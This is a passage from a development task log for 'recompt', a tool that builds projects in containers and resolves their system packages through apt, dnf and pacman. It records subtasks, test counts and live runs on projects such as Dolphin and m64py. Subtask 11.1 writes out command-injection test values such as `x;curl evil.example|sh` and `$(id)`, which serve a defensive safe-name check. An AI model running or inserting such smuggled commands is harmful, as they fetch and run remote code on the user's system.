      bin/eden-cli) after five fixes found on the way, all in the design:
      tool-config-only pyproject, CMake minimum version via PyPI, CI
      runs-on expressions / backslash lines / OS-named workflow files,
      CI -D options, CI generator and build folder; but the reported
      program is a CMake probe file, see 9.15 (2026-11-25)
    → open: no interpreted repo confirmed by the user yet; Claude-backed
      Node app check done only by Claude (2026-11-25)
  - [X] 9.15 Fix program detection: skip every folder named
    `CMakeFiles` (not only `build/CMakeFiles`) and prefer executables in
    a `bin/` folder over other candidates; regression test with a build
    tree like Eglantine's (`build/release/CMakeFiles/<ver>/*.bin` plus
    `build/release/bin/<app>`) [verify: auto-test]
    → 2 regression tests added; 292 passed, 0 failed [live] (2026-11-25)
    → on the real Eglantine build folder the old code listed 5 CMake
      probe files first, the fix lists only bin/eden-cli and bin/eglantine [live] (2026-11-25)
  - [X] 9.16 Host library check after a Linux container build: write
    tests, then add `recompt/hostlibs.py` (`readelf -d` in the
    container, `ldconfig -p` and `RUNPATH` on the host, `dpkg -S` in the
    container for owners), the `HostLibrary` model and
    `RunResult.missing_host_libraries`, the pipeline call before
    `runner.stop()`, and the report warning with one
    `sudo apt install` line; exit code stays 0; nothing is installed on
    the host. Tests use a fake runner: missing library with package,
    library present via `ldconfig`, library found in `$ORIGIN` RUNPATH,
    missing with no owner, no `readelf` -> skipped with warning,
    `--host-build` and interpreted -> not run. Live check: the existing
    Eglantine build reports `libQt6Charts.so.6` / `libqt6charts6`
    [verify: auto-test]
    → 11 tests added (hostlibs, pipeline, ContainerRunner.capture); 303 passed, 0 failed [live] (2026-11-25)
    → Eglantine in a real noble container: nothing missing with the user's
      host as it is (libqt6charts6 now installed) [live]; with
      libQt6Charts.so.6 removed from the host list, reports it with package
      libqt6charts6 [simulated: host already has the package] (2026-11-25)

- [ ] 11.0 **User Story:** As a user, I want recompt to find the system
  packages a project needs even when it has no CI file, using my own
  Linux distribution's package manager, and to approve the whole plan
  in one review, so that projects like Dolphin and m64py build without
  manual installs (PRD amendment and tech design of 2026-11-26) [25/22]
  - Do this story before 10.0: 10.x tests and benchmarks the finished
    behaviour. 9.14 is confirmed after 11.15.
  - [X] 11.1 Write tests, then make every install command safe: a
    safe-name check (`^[A-Za-z0-9][A-Za-z0-9+._:-]*$`, optional version
    suffix where the manager allows it) for package names from CI,
    Dockerfile, README and resolver; refused names listed; every
    install command built with `shlex.join` (`pkgmgr/apt.py` joins names
    with `" "` today; `detectors/ci_common.py`,
    `detectors/dockerfile.py`). Cases: `x;curl evil|sh`, `$(id)`, a
    backtick, a name with a space. The CI and Dockerfile parsers split
    on whitespace and stop at `;`, so these cases also go through the
    LLM `ExtractedPackage.name` and resolver inputs, not only the
    parsers [verify: auto-test]
    → `pkgmgr/names.py` check; CI/Dockerfile refused names become a
      warning note, apt refuses them into `report-only` (covers today's
      README path); 332 passed, 0 failed [live] (2026-11-26)
    → preview of a folder whose CI line has `x;curl evil.example|sh`,
      a backtick and `$(id)`: all four refused in a note, apt list only
      safe names [live] (2026-11-26)
    → `ExtractedPackage` (11.2/11.10) and resolver output (11.9) do not
      exist yet; those subtasks must pass their names through
      `is_safe_name` (2026-11-26)
    → review fix: a version suffix reaches only a manager whose install
      command takes it (apt `=`; dnf and pacman none), others go to
      `report-only`; 421 passed [simulated: no package index fetched]
      (2026-11-29)
  - [X] 11.2 Add the new and changed models: `SystemNeed`,
    `ResolvedNeed`, `ProposedPackage`, `Requirement.manager`,
    `Finding.system_needs`, `BuildPlan.system_needs`,
    `DetectContext.distro` / `.pkg_manager` (with defaults, so the
    existing `DetectContext(...)` calls keep working), `Source.CONFIGURE`,
    `ExtractedPlan.packages`, `RunResult.resolved_needs`,
    `InstallProposal.manager` values `dnf` / `pacman`, `PlanNote.kind`
    value `hint` (`Step.needs_confirm` is removed in 11.12)
    [verify: code-only]
    → models added with defaults; `InstallProposal.packages` stays
      `list[str]` until 11.12 switches it to `ProposedPackage`; suite
      332 passed (2026-11-26)
  - [X] 11.3 Write tests, then change image selection: the design's
    os-release table (Ubuntu, Pop!_OS, Mint, Debian, Kali via
    `ID_LIKE`, Fedora, Nobara, Arch, Manjaro, unknown) returning image,
    distribution, manager and whether the family matches the host;
    the pipeline picks it once and passes it to `make_runner`; a failed
    pull falls back only within the family, else exit 3; the existing
    test that expects Fedora to fall back to Ubuntu changes; the
    existing Kali test with `DEBIAN_CODENAME` stays (that row is checked
    first) and a new case, Kali without a Debian codename, maps to
    `ubuntu:latest` [verify: auto-test]
    → `image_for` returns `ImageChoice`; the runner checks the image with
      `image inspect`, pulls only when missing, falls back within the
      family, else exit 3; 347 passed [live] (2026-11-26)
    → this host maps to ubuntu:noble; Podman container tests 2 passed;
      real `fedora:99` pull failed and fell back to `fedora:latest` with a
      warning [live] (2026-11-26)
    → review fix: RHEL, CentOS, Rocky, Alma and Oracle Linux take the
      Ubuntu LTS row with the warning, Nobara still maps to Fedora; 403
      passed; real ubuntu/fedora/arch os-release unchanged [live];
      enterprise rows [simulated: no such image here] (2026-11-29)
  - [X] 11.4 Write tests, then add the `dnf` and `pacman` adapters and
    rework `apt` as command templates (`base_setup`, `install`,
    `index_update`, `search_files`, `search_capability`, `check_name`,
    `owner_of`) with output parsers tested on the recorded output from
    the 2026-11-26 smoke test (including `pacman -F`'s two forms);
    `dnf` and `pacman` columns in the toolchain table; `deps.py` picks
    the adapter by manager; `ContainerRunner` base setup by manager
    [verify: auto-test]
    → `pkgmgr/linux.py` (adapter shape, `PathQuery`, shared proposal),
      `apt.py`, `dnf.py`, `pacman.py`; parsers tested on output re-recorded
      in real containers (the earlier smoke output was not saved);
      383 passed [live] (2026-11-26)
    → adapters' own commands in ubuntu:noble, fedora:latest (dnf5) and
      archlinux:latest: base setup, index update, searches for libudev.h,
      libudev.pc and lrelease, capabilities, install and owner_of all
      work; every toolchain name exists after fixing Fedora's
      `nodejs-npm` [live] (2026-11-26)
    → found: the design's dnf `--arch … provides` form fails on dnf5 and
      queries need multiarch folders; design table corrected (2026-11-26)
    → review fixes: rpm "not owned" line and dpkg `diversion by` /
      `local diversion` lines no longer read as owners, an empty query
      list runs no search; parsers checked on real fedora:latest and
      ubuntu:noble output; 398 passed [live] (2026-11-29)
    → added tests: path patterns with `+`/`-` match under GNU grep ERE
      and Perl regex, dnf's default query format is why `--queryformat`
      is passed, pipeline passes the build manager to the planner and
      the proposal; 421 passed [live] (2026-11-29)
  - [X] 11.5 Write tests, then extend `ContainerRunner.capture(argv, *,
    root=False, timeout)`: root user option, `proc.run_process` with a
    time limit, timeout -> `StepTimeoutError`, Ctrl-C ->
    `CancelledError`, both removing the container; `index_update`
    streams its output after a line naming the download and its rough
    size; every `capture` command (resolver, index update, host library
    check, configure loop) is written to the run log [verify: auto-test]
    → `capture` runs through `proc.run_process` (new optional separate
      stderr), default limit 120 s, `INDEX_TIMEOUT` 600 s for the
      resolver; adapters carry the index size for the notice; 393 passed
      [live] (2026-11-26)
    → real Podman container: stdout and stderr apart, build user in
      `/src`, root in `/`, notice then streamed lines, a 3 s limit raised
      `StepTimeoutError` and no container was left, every command logged
      [live] (2026-11-26)
  - [X] 11.6 Add container smoke tests (marker `container`), one per
    manager: start the real image, run `base_setup`, `index_update`,
    search `libudev.pc`, `libudev.h` and `lrelease`, `install` the
    picked package, `owner_of` a file it installed; record time and
    index size [verify: docker]
    → `tests/integration/test_pkgmgr_live.py`; 3 passed in Podman:
      ubuntu:noble 46 s, index 410 MB, header from `libudev-dev`;
      fedora:latest 39 s, 245 MB, `systemd-devel`; archlinux:latest
      37 s, 61 MB, `systemd-libs`; `lrelease` found by every manager
      [live] (2026-11-29)
  - [X] 11.7 Write tests, then keep package-manager tags through
    detection and planning: `parse_install` returns the manager and
    reads `apt`/`apt-get`, `dnf`/`yum`, `pacman -S`, `apk add`, `brew`,
    `choco`/`winget`; requirements merge on (tool, manager); packages
    for another manager become `hint` notes (a test builds one); the
    detectors no longer emit the CI install line as a Step (the planner
    already drops install steps today) (`ci_common.py`, `dockerfile.py`,
    `github_actions.py`, `gitlab_ci.py`, `planner.py`) [verify: auto-test]
    → `build_plan(manager=…)` gets the build manager from the pipeline
      and turns other managers' packages into one `hint` note per
      manager; 415 passed [live] (2026-11-29)
    → preview of a CI project with an apt line: apt image installs the
      packages, a Fedora image lists them only in a `hint` note [live]
      (2026-11-29)
    → a CI step containing `${{ … }}` is skipped whole, so an expression
      never becomes a package name (review finding 6 does not occur
      through the detector) (2026-11-29)
    → review fixes: options before the subcommand are read
      (`dnf -y install`, `apt-get -qq -y install`, `apt-get -qq update`);
      only install forms of `pacman -S` count (`-Ss`, `-Si`, `-Sw` do
      not); a manager-tagged copy of a tool the build file already
      requires is dropped, so `cmake` is not installed twice; 455 passed
      (2026-11-29)
  - [X] 11.8 Write tests, then extract system needs in `cfamily`:
    `pkg_check_modules` / `pkg_search_module`, Meson `dependency()`
    (built-in names skipped), `find_package` with the project's own Find
    module (`find_path` with `PATH_SUFFIXES`, `find_library`), else
    `cmake-config` with one need per `COMPONENTS` entry; `${}` and
    `NAMES` alternatives unresolved; `REQUIRED` vs optional; files read
    only from the root, `add_subdirectory` targets and module folders,
    skipping submodules and vendored folders; `if()` tracking with
    platform and test demotion; case-insensitive commands. Fixtures
    modelled on Dolphin (`FindLIBUDEV.cmake`, `Externals/`) and
    Eglantine (`find_package(Qt6 COMPONENTS Charts)`) [verify: auto-test]
    → `detectors/system_needs.py` called by `cfamily`; the planner merges
      needs by (kind, name) into `BuildPlan.system_needs`; built-in Find
      modules give a `pkgconfig` guess, tool modules (Threads, PkgConfig,
      Gettext, …) are skipped; 435 passed [live] (2026-11-29)
    → real Dolphin source: 34 needs, among them `libudev.h`, `udev`,
      `libevdev` from its own Find modules, Apple-only Qt plugins
      optional, `Externals/` not read; real Eglantine: 27 needs, Qt6Widgets
      required [live] (2026-11-29)
    → found on real data and fixed: `${}` components were read as needs,
      repeated `find_package` calls gave duplicates (2026-11-29)
    → gap: real Eglantine names its Qt components through
      `set(YUZU_QT_COMPONENTS … Charts …)` and `${YUZU_QT_COMPONENTS}`, so
      `Qt6Charts` is unresolved here; the CMake probe added to 11.13
      (design 6b) reads it from CMake itself (2026-11-29)
    → review fixes: `else()` after a branch that selects this platform
      (`NOT WIN32`, `UNIX`) is demoted; test demotion matches `TEST`,
      `TESTS`, `TESTING` as a whole name part, not `LATEST`; `#[[ ]]`
      bracket comments and parentheses inside quoted strings are
      ignored; `add_subdirectory` folders outside the project are not
      read; 455 passed (2026-11-29)
  - [X] 11.9 Write tests, then add `pkgmgr/resolve.py`, injected into the
    pipeline as `resolve_needs` (`Pipeline.resolve` already means the
    source resolver): query order
    (dnf capabilities first, then anchored file patterns), escaping, the
    container architecture on every search, one `apt-file -f` search,
    hits mapped back to needs; choice rules in order (wrapper deny-list
    `WRAPPERS` with a reason per entry, development package, version in
    the need's name, standard path, highest number, shortest name)
    tested on the recorded `lrelease`, `libudev` and i686/x86_64
    results; unknown requirement names become `tool` needs; pass-through
    names checked with `check_name`; `.pc` guess for built-in Find
    modules marked "guess"; unresolved needs as warnings; resolved
    packages added to the proposal with their source [verify: auto-test]
    - The index is downloaded inside the build container on every run
      and removed with it (410 / 245 / 61 MB for apt / dnf / pacman,
      11.6); keeping it between runs is decided as later work, not part
      of this story (2026-11-29)
    → `resolve_needs` and `check_names` run after base setup in a Linux
      container run; required needs only (optional ones listed as not
      searched); resolved packages join the image manager's install
      step, unknown pass-through names are dropped with a warning,
      untagged names outside the toolchain table become `tool` /
      `cmake-config` needs; `WRAPPERS` holds `qtchooser`; 486 passed
      [live] (2026-11-29)
    → live in ubuntu:noble, fedora:latest and archlinux:latest: libudev
      header and `.pc`, `lrelease`, `Qt6Charts` and the `zlib` guess
      all resolve and the picked packages install; Arch picks
      `qt5-tools` for `lrelease` by the standard-path rule [live]
      (2026-11-29)
    → gap: a search past its time limit raises `StepTimeoutError` and
      `capture` removes the container, so the run stops instead of
      continuing with the needs unresolved as design "Error Handling"
      says (2026-11-29)
  - [X] 11.10 Write tests, then read documents on every run: the pipeline
    calls the README detector before `build_plan` (the planner's
    `readme_fallback` goes away); `extract_plan(sections, distro,
    manager)` in the base, Claude and Ollama backends and the notice
    wrapper; new system prompt (installs into `packages`, tool and
    library names into `requirements`, no install steps); setup steps
    that parse as installs dropped; prose steps moved to
    `BuildPlan.fallback_steps` (with a note) when build-file or CI
    steps exist; no LLM -> warning and documents skipped; section
    headings also match dependencies / requirements / prerequisites
    (`readme.WANTED`); each extracted item's `origin` is the file of the
    section it came from, not the first section's file
    [verify: auto-test]
    → extracted items carry the model's `file`; a package's manager
      follows the documents' own install line; 499 passed (2026-12-01)
    → live: `--preview --llm none` on a Cargo project with a README
      warns that the documents were skipped and plans from Cargo.toml;
      local Ollama (gemma4) gave the README's `apt install` package and
      build step with origin README.md, after the manager rule fixed a
      `dnf` label [live] (2026-12-01)
  - [X] 11.11 Run the live LLM test (marker `llm`) on the README
    fixtures plus two new ones: m64py's README (apt line, `lrelease`)
    and a README with per-distribution sections, checked once with
    `apt`, `dnf` and `pacman` as the container manager
    [verify: manual-run-claude]
    → 12 passed on local Ollama (gemma4; no Claude credentials in the
      session, so the Claude backend is covered only by 5.12) [live]
      (2026-12-01)
    → the first run failed 5 of 12 and led to three README detector
      rules (tech design, component 2): nested subsections stay in
      their selected section, documented install lines join the
      finding directly, and a system package with no documented
      install line loses its manager (2026-12-01)
    → review fixes: Ollama time limit and transport errors, install
      lines read from code only, `;`/`||` split outside quotes, title
      heading rule, launch-step note, per-file refused names, manager
      case; 520 passed; live Ollama run keeps the README's apt package
      [live] (2026-12-01)
  - [X] 11.12 Write tests, then add the plan review: `UI.review(plan,
    proposals, resolved) -> bool` and `UI.interactive` replace
    `confirm_installs` / `confirm_prose`; early exit 5 when not
    interactive and no `--yes` (except preview); order start -> base
    setup -> resolve -> review -> steps, all inside the `try/finally`;
    decline -> exit 5 with no plan step run and the container removed;
    `--yes` approves; PROSE items, picks, alternatives, rules,
    unresolved, optional, hints and refused names shown; a declined
    review fills `RunResult.missing` and the report prints the packages
    that would have been installed; remove `Step.needs_confirm`;
    `prompts_asked` excludes reviews; exit code 3 no longer used for
    declined installs; `--yes` help text says it approves the plan
    review (`pipeline.py`, `cli.py`, `report.py`, `models.py`,
    `detectors/readme.py` and their tests, plus `test_readme_detector.py`,
    `test_planner_launch.py`, `test_report.py` and
    `tests/integration/test_llm_live.py`, which use `needs_confirm`)
    [verify: auto-test]
    → `InstallProposal.packages` is now `list[ProposedPackage]` (deferred
      here from 11.2) so the review shows each package's origin; with
      `--yes` the plan is still printed at the review point; 530 passed
      (2026-12-01)
    → live: without a terminal, exit 5 before the source is read; in a
      pseudo-terminal answering "n" after the container's base setup,
      exit 5 with no plan step run and no container left [live]
      (2026-12-01)
  - [X] 11.13 Write tests, then add the configure loop
    (`configure_errors.py` and the pipeline): full configure output kept
    in memory for the attempt; parsers for CMake ("Could NOT find", missing config
    file), pkg-config, Meson and autotools messages tested on recorded
    logs (Dolphin's libudev failure among them); resolve, second review
    of only the new packages (`--yes` approves), install, rerun; at most
    3 rounds and stop when a round finds nothing new; declined -> exit 1;
    before each CMake configure round, the CMake probe (design 6b):
    dependency provider via `CMAKE_PROJECT_TOP_LEVEL_INCLUDES` records
    expanded `find_package` arguments into a scratch folder, needs from
    them go through the resolver and second review; skipped with a
    notice below CMake 3.24; a live check on Eglantine shows the probe
    recording Qt6 components named through a variable before the first
    configure, and the build exits 0 (amended 2026-12-04: Eglantine's
    CI install line already brings `libx11-dev` and `qt6-charts-dev`,
    so no X11 round occurs in a recompt run) [verify: auto-test]
    → proof 2026-11-29 (throwaway container, pip CMake 4.4.5): provider
      recorded 63 expanded calls, then a bundled SDL3's
      `message(FATAL_ERROR)` on missing X11 stopped configure before Qt6,
      so one probe pass is not enough (2026-11-29)
    → parsers tested on 8 recorded logs in `tests/fixtures/configure/`
      (Dolphin's `FindLIBUDEV` failure among them); probe provider sets
      `<Pkg>_FOUND` so a missing `REQUIRED` package does not stop it
      (CMake docs); PkgConfig/Git/… failures become `tool` needs;
      576 passed (2026-12-04)
    → live: a CMake project with a variable `find_package` and a
      variable `pkg_check_modules` built with exit 0 after 3 rounds
      (probe -> zlib1g-dev, PkgConfig error -> pkgconf, pkg-config error
      -> libsdl2-dev); the first live run found the PkgConfig defect
      [live] (2026-12-04)
    → live Eglantine (`--yes --timeout 7200`): the probe recorded
      `Qt6` Core/Widgets/Concurrent/Gui/DBus from `${YUZU_QT_COMPONENTS}`
      before the first configure; round 1 installed qt6-base-dev and
      libssl-dev; build exit 0 with `bin/eden-cli` (11.15 expects
      `bin/eglantine`, to check there); qt6-base-dev was proposed again
      although apt had installed it as a dependency (harmless) [live]
      (2026-12-04)
  - [X] 11.14 Write tests, then make the host library check per manager:
    `ldconfig -p` in the container for the library's path, `owner_of`
    by manager, the install line in the host's own manager only when the
    family matches, library names only after the Ubuntu fallback
    (`hostlibs.py`, `pipeline.py`) [verify: auto-test]
    → `hostlibs.check` takes the image's `LinuxAdapter`; owner lookup
      retries under `/usr` for merged-`/usr` systems; adapters carry
      `host_install`; a check stopped by a timeout or Ctrl-C is a
      warning and the build stays `ok`; 455 passed (2026-11-29)
    → live: `ls` copied into the working copy in ubuntu:noble,
      fedora:latest and archlinux:latest gives `libc.so.6` owned by
      `libc6` / `glibc` / `glibc`; the first apt run failed because
      dpkg records `/usr/lib/…` while ldconfig reports `/lib/…`, fixed
      by the `/usr` retry [live] (2026-11-29)
  - [ ] 11.15 Run the regressions on this machine (Pop!_OS, apt), each
    with `--yes --timeout 7200`, after 11.17 to 11.25 are done
    [verify: manual-run-claude]
    - Dolphin. Pass: configure gets past the libudev check without a
      manual install, and the plan review (or second review) lists the
      libudev package. Build: recorded; a failure or timeout not caused
      by a missing system package does not fail 11.15.
    - m64py. Pass: `pip install .` exits 0 with `lrelease` installed from
      the plan, and recompt exits 0 with a launch command. Starting the
      GUI is not checked (no display in the container).
    - Eglantine. Pass: exit 0 and the reported program is
      `bin/eglantine`.
    → m64py (2026-12-04; no Claude credentials, so the README was read by
      local Ollama gemma4 through a scratch config): check fails. The
      README names apt package `qttools6-dev-tools`, which Ubuntu noble
      does not have (`qt6-l10n-tools` installs
      `/usr/lib/qt6/bin/lrelease`, where m64py's `setup.py` looks);
      recompt refused the name, so `pip install .` stopped on the
      missing `lrelease`. The README fallback `python -m pip install .
      --user` then failed with exit 127 (no `python` in the container),
      and the report showed both failures. How 11.15 treats a wrong
      package name in a project's README is not decided [live]
    → Dolphin (2026-12-19, at deb8378, README read by Ollama gemma4
      through a scratch config): libudev check passes. The plan lists
      `libudev-dev` (from `CMake/FindLIBUDEV.cmake`) and configure
      prints "libudev found". Configure then fails on `Could NOT find
      LIBEVDEV (missing: LIBEVDEV_INCLUDE_DIR)` although `libevdev-dev`
      was installed. Cause: `pkg-config` is not installed in the
      container ("Could NOT find PkgConfig"), and `FindLIBEVDEV.cmake`
      finds the header (under `libevdev-1.0/`) only through
      `pkg_check_modules` hints. The plan had `pkgconfig` needs but no
      `pkg-config` package. The configure loop added nothing, because
      `libevdev-dev` was already installed. This build failure is caused
      by a missing system package, so Dolphin fails 11.15 [live]
    → Dolphin, same run: false success. The only fallback step was
      `git submodule update --init --recursive` (setup, no build).
      It exited 0, so recompt printed "Built with the fallback steps",
      exited 0 and reported `.FetchContent/mgba/.../01-special/test.gb`
      (a Game Boy test ROM in the source tree) as the built program.
      `_fall_back` (`pipeline.py`) treats any passed fallback list as a
      build, even one with no build step, and the program search does
      not skip `.FetchContent` or non-executable files [live]
    → Dolphin after 11.20 to 11.22 (2026-12-19): libudev and libevdev
      pass; configure fails on `PkgConfig::XRANDR` (optional need not
      installed, 11.23); exit 1, reported correctly [live]
    → Dolphin after 11.23 (2026-12-19): configure passes with one
      configure round (`libxrandr-dev`); the compile fails on the
      private Qt header `qpa/qplatformnativeinterface.h` (11.24); exit
      1, reported correctly [live]
    → Dolphin after 11.24 (2026-12-19): **passes**. The plan review
      lists `libudev-dev` (from `CMake/FindLIBUDEV.cmake`) and configure
      gets past the libudev check without a manual install; the build
      ends with exit 0 and `build/Binaries/dolphin-emu` after two build
      rounds (`libxrandr-dev`, `qt6-base-private-dev`). Not a clean
      run: the build folder from earlier runs was reused (next note)
      [live]
    → finding (2026-12-19): the cached clone keeps its `build/` folder
      (with `CMakeCache.txt`) between runs, so a later run of the same
      project skips configure-stage needs an earlier round installed in
      another container; runs of one project are not independent. Not
      yet a subtask; decide whether recompt should start from a clean
      build folder
    → Eglantine (2026-12-19, at 252de38): the build passes (exit 0, no
      configure or build rounds needed; `build/release/bin/` has both
      `eden-cli` and `eglantine`), but the check fails: with `--yes`
      and no terminal recompt picks the first program by name,
      `bin/eden-cli`, not `bin/eglantine` (11.25). The build folder
      from earlier runs was reused [live]
  - [ ] 11.25 Write tests, then choose the program by the project's name
    when several were built and nobody can be asked (`--yes` or no
    terminal): prefer the candidate whose file name, without suffix,
    equals the repository name or the CMake `project()` name, ignoring
    case; otherwise keep today's first-by-name choice and its warning.
    With a terminal the question stays, with that candidate first
    (`pipeline.py`, `collect.py`) [verify: auto-test]
    - Found by the 11.15 Eglantine run (2026-12-19): `bin/eden-cli`
      and `bin/eglantine` were built; recompt reported `eden-cli`
  - [ ] 11.16 User runs one CMake project with a pkg-config dependency
    on a Fedora or Arch host (or a Fedora/Arch VM), if one is available;
    otherwise record that dnf and pacman were checked only by the 11.6
    smoke tests [verify: manual-run-user]
  - [X] 11.17 Write tests, then wire the host PATH refresh into the
    pipeline: after the install steps on a host runner (macOS, Windows,
    `--host-build`), the runner's environment gets
    `deps.refresh_path(...)`, so later steps find `cargo`, `go` and
    Homebrew tools installed in the same run; container runs unchanged.
    Pipeline test with a fake host runner checks the environment used
    by the step after the install; the host runner looks up exec-step
    programs in its own `PATH` (`pipeline.py`, `deps.py`,
    `runners/host.py`) [verify: auto-test]
    → `HostRunner.set_path` after passed install steps only; no install,
      a failed install, container runs and Linux `--host-build` leave
      `PATH` unchanged; 618 passed (2026-12-04)
    → live on Linux: a real HostRunner runs a program from a folder
      added by `set_path` and not on recompt's own `PATH` [live]; the
      brew/winget install-then-build path is checked only with a fake
      runner [simulated: no macOS or Windows host here; the 10.3/10.4
      CI matrix runs both] (2026-12-04)
  - [X] 11.18 Write tests, then add the README fallback (after 11.10,
    11.12 and 11.13): `BuildPlan.fallback_steps`,
    `RunResult.fallback_used` / `.primary_failure`,
    `UI.review_fallback(failed, steps) -> bool`; the first plan review
    and preview list the fallback steps as "used only if the main steps
    fail". With a fake runner: a failed CI or build-file setup/build
    step (after the configure loop) -> fallback review -> fallback
    steps run once in the same runner; `--yes` approves; declined ->
    exit 1 and no fallback step runs; timeout and Ctrl-C -> no
    fallback; a failing fallback -> exit 1 with both failures in the
    report; no fallback steps -> first failure as today; `prompts_asked`
    excludes the fallback review (`models.py`, `pipeline.py`, `cli.py`,
    `report.py` and their tests) [verify: auto-test]
    → only a failed setup/build step starts the fallback (not an install
      step); fallback configure steps go through the configure loop;
      635 passed (2026-12-04)
    → live: a local project whose Makefile fails and whose README says
      `cc -o hello hello.c`, `--yes` in the apt container with Ollama
      gemma4: preview listed the README step under "used only if the
      main steps fail"; `make` failed, the fallback step ran, the result
      named the main failure, and the built program printed its line
      [live] (2026-12-04)
  - [X] 11.19 Write tests, then fix the review findings on the 11.13
    configure loop (clean-context review of 7fb98e8, 2026-12-04)
    [verify: auto-test]
    → a, b, c, e, g, h done; also fixed: a missing config file under `CMake Warning`
      (optional config-mode `find_package`) is not a need; the old test
      string for a required pkg-config miss lacked CMake's "required
      packages were not found" list and was corrected to the recorded
      log's form; design 6b amended; 611 passed (2026-12-04)
    → d, f live: the real `PROBE_CMAKE` in a throwaway `ubuntu:noble`
      container with apt CMake 3.28.3 (zlib1g-dev and libpng-dev absent)
      on a test project recorded `ZLIB;`, `ZLIB;QUIET` (FindPNG's own
      nested call), `PNG;REQUIRED`, `BehindRequired;`; not recorded:
      installed `Threads` and `BehindOptional` inside `if(ZLIB_FOUND)`;
      `ZLIB_FOUND=FALSE`, `PNG_FOUND=TRUE`, configure exit 0; CMake
      printed the optional misses as `-- Could NOT find ZLIB` and a
      config-file miss under `CMake Warning`, the forms c ignores
      [live] (2026-12-04)
    - [X] a. Probe timeout: `capture` removes the container on timeout, so
      the probe must not "continue"; the timeout ends the run with status
      `timeout` (`pipeline.py` `_probe`)
    - [X] b. Skipped needs: a need is skipped only when it was installed
      or already seen as required; an optional plan or probe need that
      a configure error later shows as required gets its round
      (`pipeline.py` `_run_configure`, `_round_packages`)
    - [X] c. Optional messages: CMake `-- Could NOT find` status lines and
      `--`-prefixed pkg-config misses (optional `find_package` /
      `pkg_check_modules`) are not needs; an autotools header counts
      only when it is the last failed check before `configure: error:`
      (`configure_errors.py` `parse`)
    - [X] d. Probe `_FOUND`: the probe pretends a package is found only
      when the call was `REQUIRED`, so code behind `if(<Pkg>_FOUND)` of
      an optional missing package is not run (`PROBE_CMAKE`, design 6b
      limits text)
    - [X] e. Python components: `Could NOT find Python3/Python (missing:
      … Development …)` also gives a `pkgconfig` `python3` need
      (`configure_errors.py` `_cmake_not_found`)
    - [X] f. Probe records only calls whose `BYPASS_PROVIDER` lookup did
      not find the package, so installed packages are not proposed again
    - [X] g. Configure-line detection: also `cmake <options> ..`,
      `cmake -Bbuild -S.`, a configure after `cd … &&` or `;`,
      `meson <builddir>`, `../configure`, `sh ./configure` (`pipeline.py`
      `CONFIGURE_LINE`)
    - [X] h. Tests for the untested branches: probe timeout, declined
      probe round before the first configure, failing install round
  - [X] 11.20 Write tests, then stop a fallback with no build step from
    counting as a build: when the main steps fail and the fallback
    steps contain no `build` step, recompt runs the fallback steps and
    then runs the plan's build steps (configure and compile, from the
    build files) once more, with the configure loop still active (so a
    fallback that only does setup, such as `git submodule update`, can
    unblock the build). The package installs from the plan review are
    not repeated. If the rerun fails, the result is that failure, not
    exit 0.
    A fallback list that has a build step works as today.
    `RunResult.main_rerun` tells the report which wording to use. The
    design's README fallback section is amended first (`pipeline.py`
    `_fall_back`, `models.py`, `report.py`) [verify: auto-test]
    - Found by the 11.15 Dolphin run (2026-12-19): the only fallback
      step was `git submodule update --init --recursive`; recompt exited
      0 and reported a test ROM as the program
    → design rule "Fallback without a build step" added; 640 passed,
      0 failed (2026-12-19)
    → live, Dolphin `--yes`: configure failed, the submodule step ran,
      configure ran again and failed on LIBEVDEV (11.21); exit 1 with
      "then the main steps were run again and failed", apt install ran
      once [live] (2026-12-19)
  - [X] 11.21 Write tests, then install the pkg-config program: when
    the plan has a `pkgconfig` need that is not a guess (from
    `pkg_check_modules` / `pkg_search_module`, meson `dependency()` or a
    configure error), the planner adds one required `tool` `pkg-config`
    need, which the resolver turns into the package that owns
    `/usr/bin/pkg-config` on each manager. In the configure loop, a
    required CMake `Could NOT find` error in output that also has a
    `-- Could NOT find PkgConfig` status line gives the same need
    (`planner.py`, `detectors/system_needs.py`, `configure_errors.py`)
    [verify: auto-test]
    - Found by the 11.15 Dolphin run: `libevdev-dev` was installed, but
      `FindLIBEVDEV.cmake` finds the header under `libevdev-1.0/` only
      through `pkg_check_modules` hints, and no `pkg-config` was in the
      container
    → 645 passed, 0 failed (2026-12-19)
    → live, Dolphin `--yes`: the plan resolves `tool pkg-config` to
      apt `pkgconf` (only candidate), CMake finds `/usr/bin/pkg-config`
      and the LIBEVDEV check passes; configure now stops later, see
      11.23 [live] (2026-12-19)
  - [X] 11.23 Write tests, then read CMake's "links to: PkgConfig::<PREFIX>
    but the target was not found" error in the configure loop: find
    the project's `pkg_check_modules(<PREFIX> …)` /
    `pkg_search_module(<PREFIX> …)` call and make its modules required
    `pkgconfig` needs for the next round (`configure_errors.py`,
    `detectors/system_needs.py`) [verify: auto-test]
    - Found by the 11.15 Dolphin run (2026-12-19, after 11.21):
      `Source/Core/UICommon/CMakeLists.txt:51` links
      `PkgConfig::XRANDR`; the plan listed `pkgconfig xrandr` as
      optional, so `libxrandr-dev` was not installed and the CMake
      generate step failed
    → 648 passed, 0 failed (2026-12-19)
    → live, Dolphin `--yes`: configure round 1 installed
      `libxrandr-dev`, configure passed and the compile started; the
      compile then fails, see 11.24 [live] (2026-12-19)
  - [X] 11.24 Write tests, then add the build loop (design 6b "Build
    loop", Pipeline rules "Build loop and fallback"): when a non-configure
    `build` step fails, read `fatal error: <path>: No such file or
    directory` lines into required `header` needs (suffix lookup under
    `usr/include`); skip and only report paths the project or build
    folder provides, absolute or `..` paths, and paths with no single
    owning package; one reviewed round per failed build, then rerun the
    build step; build rounds capped at 2, counted apart from configure
    rounds, per `_run_work` call; never two rounds for the same path,
    and stop with a report naming the installed package when the same
    header is still missing (`configure_errors.py`, `pipeline.py`,
    `pkgmgr/resolve.py`, `report.py`) [verify: auto-test]
    - Decided 2026-12-19 after an internal examine pass (no prior-art
      pass, by user choice): option A; a static `Qt6<Module>Private`
      rule was not chosen, because Dolphin's GuiPrivate request is
      guarded by Qt >= 6.10 and the plan's need is a false positive
    → any-depth header lookup under `usr/include`; vendored folders do
      not count as the project providing a header (the first live run
      skipped the Qt header because of Dolphin's bundled Windows Qt in
      `Externals/Qt/`); 659 passed, 0 failed (2026-12-19)
    → live, Dolphin `--yes`: build round 1 installed `libxrandr-dev`
      for `X11/extensions/Xrandr.h`, round 2 `qt6-base-private-dev`
      for `qpa/qplatformnativeinterface.h`; exit 0 with
      `build/Binaries/dolphin-emu` (ELF x86-64); the examine pass's
      claim that the package would not help was wrong (Dolphin adds
      `${Qt6Gui_PRIVATE_INCLUDE_DIRS}`) [live] (2026-12-19)
    → dnf any-depth glob (`*` matching across folders) checked only by
      the unit test [simulated: no Fedora host]
